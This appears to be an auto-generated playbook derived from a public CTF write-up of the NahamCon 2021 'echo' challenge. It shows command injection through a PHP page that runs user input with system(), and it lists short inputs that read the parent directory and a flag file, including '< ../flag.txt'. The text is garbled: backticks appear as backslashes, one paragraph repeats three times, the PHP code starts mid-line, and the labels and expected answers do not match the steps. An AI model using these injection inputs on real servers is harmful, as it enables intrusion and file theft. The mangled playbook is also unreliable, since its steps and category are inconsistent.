# echo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6A3EFB0174808D11`
> Repository: xnomas/Nahamcon-2021-Writeups
> Original path: echo/README.md
> Source: https://github.com/xnomas/Nahamcon-2021-Writeups/blob/b043e15b29b0613b1f5748449a934c4a180fcdf8/echo/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Using \something\ we get command injection. Running \ls\ we can see index.php in the current directory. We can cat it out!:

## Concept

Using \something\ we get command injection. Running \ls\ we can see index.php in the current directory. We can cat it out!:

## Objective

Reproduce the documented solution for echo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Escaping
- Exploitation
- Exploitation (command 2)

## Phases

### analysis: Escaping

Using \something\ we get command injection. Running \ls\ we can see index.php in the current directory. We can cat it out!:

```php
?~\\\\]/', $to_echo)
     ) {
         print "Hey mate, you seem to be using some characters that makes me wanna throw it back in your face >:(";
     } elseif ($to_echo == "cat") {
         print "Meowwww... Well you asked for a cat didn't you? That's the best impression you're gonna get :/";
     } elseif (strlen($to_echo) > 15) {
         print "Man that's a mouthful to echo, what even?";
     } else {
         system($cmd);
     }
 } else {
     print "Alright, what would you have me say?";
 }
  ?>
```

**Expected:** `cat index.php`

### exploitation: Exploitation

Now we can have a look at the parent directory: How can we read flag.txt? From the source code we know that our input must be under smaller or equal to 15 characters. So the following doesn't work (and I tried it all):

Documented artifact:
less ../flag.txt
more ../flag.txt
cat ../flag.txt
nl ../flag.txt

**Expected:** `ls ../`

### exploitation: Exploitation (command 2)

Now we can have a look at the parent directory: How can we read flag.txt? From the source code we know that our input must be under smaller or equal to 15 characters. So the following doesn't work (and I tried it all):

Documented artifact:
`< ../flag.txt`

<REDACTED_FLAG>

**Expected:** `ls ../`

## Source

- Repository: `xnomas/Nahamcon-2021-Writeups`
- Path: `echo/README.md`
- Commit: `b043e15b29b0613b1f5748449a934c4a180fcdf8`
- URL: https://github.com/xnomas/Nahamcon-2021-Writeups/blob/b043e15b29b0613b1f5748449a934c4a180fcdf8/echo/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
